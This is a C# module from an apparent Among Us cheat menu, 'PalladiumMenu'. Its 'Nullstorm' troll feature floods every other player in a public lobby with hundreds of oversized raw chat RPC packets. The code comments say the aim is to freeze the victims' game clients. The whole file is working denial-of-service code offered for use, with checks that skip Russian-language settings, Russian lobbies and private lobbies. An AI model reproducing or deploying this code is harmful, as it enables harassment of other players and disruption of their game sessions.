using AmongUs.Data;
using AmongUs.GameOptions;
using AmongUs.InnerNet.GameDataMessages;
using Hazel;
using InnerNet;

namespace PalladiumMenu.modules.troll
{
	// Ported from Nocturne's Nullstorm
	// Sends raw SendChat RPCs with oversized messages directly to every other player in the lobby
	// The vanilla game never sends chat messages this large, so clients are not prepared to handle a flood of them and can freeze
	internal static class Nullstorm
	{
		private const int PayloadLength = 1000;
		private const int BurstsPerTarget = 7;
		private const int PacketsPerBurst = 50;

		public static string GetRestrictionReason()
		{
			if(DataManager.Settings != null && DataManager.Settings.Language != null && DataManager.Settings.Language.CurrentLanguage == SupportedLangs.Russian)
			{
				return "This feature is disabled when the game language is Russian.";
			}

			InnerNetClient net = AmongUsClient.Instance;
			if(net == null || net.GameId == 0) return null;

			if(!net.IsGamePublic)
			{
				return "This feature cannot be used in private lobbies.";
			}

			IGameOptions options = GameOptionsManager.Instance != null ? GameOptionsManager.Instance.CurrentGameOptions : null;
			if(options != null && (options.Keywords & GameKeywords.Russian) != 0)
			{
				return "This feature cannot be used in Russian lobbies.";
			}

			return null;
		}

		public static void Trigger()
		{
			InnerNetClient net = AmongUsClient.Instance;
			PlayerControl me = PlayerControl.LocalPlayer;
			if(net == null || me == null || me.Data == null || net.GameId == 0)
			{
				PalladiumMenuPlugin.notifications.Send("Nullstorm", "You must be in a game for this feature to work.");
				return;
			}

			string restriction = GetRestrictionReason();
			if(restriction != null)
			{
				PalladiumMenuPlugin.notifications.Send("Nullstorm", restriction);
				return;
			}

			int hits = 0;
			foreach(PlayerControl player in PlayerControl.AllPlayerControls)
			{
				if(player == null || player.Data == null || player.Data.Disconnected) continue;
				if(player.OwnerId == net.ClientId) continue;

				for(int burst = 0; burst < BurstsPerTarget; burst++)
				{
					SendTo(net, player);
				}

				hits++;
			}

			if(hits > 0)
			{
				PalladiumMenuPlugin.notifications.Send("Nullstorm", $"Stormed {hits} players.", 5);
			}
			else
			{
				PalladiumMenuPlugin.notifications.Send("Nullstorm", "There are no other players in the lobby.");
			}
		}

		private static void SendTo(InnerNetClient net, PlayerControl target)
		{
			int gameId = net.GameId;
			int ownerId = target.OwnerId;
			uint netId = target.NetId;

			for(int i = 0; i < PacketsPerBurst; i++)
			{
				MessageWriter writer = MessageWriter.Get(SendOption.Reliable);
				try
				{
					// GameDataTo packet addressed to the target client
					writer.StartMessage(InnerNet.Tags.GameDataTo);
					writer.Write(gameId);
					writer.WritePacked(ownerId);

					// SendChat RPC for the target's PlayerControl with an oversized chat message
					writer.StartMessage((byte)GameDataTypes.RpcFlag);
					writer.WritePacked(netId);
					writer.Write((byte)RpcCalls.SendChat);
					writer.Write(new string('A', PayloadLength) + i);

					writer.EndMessage();
					writer.EndMessage();

					net.SendOrDisconnect(writer);
				}
				finally
				{
					writer.Recycle();
				}
			}
		}
	}
}
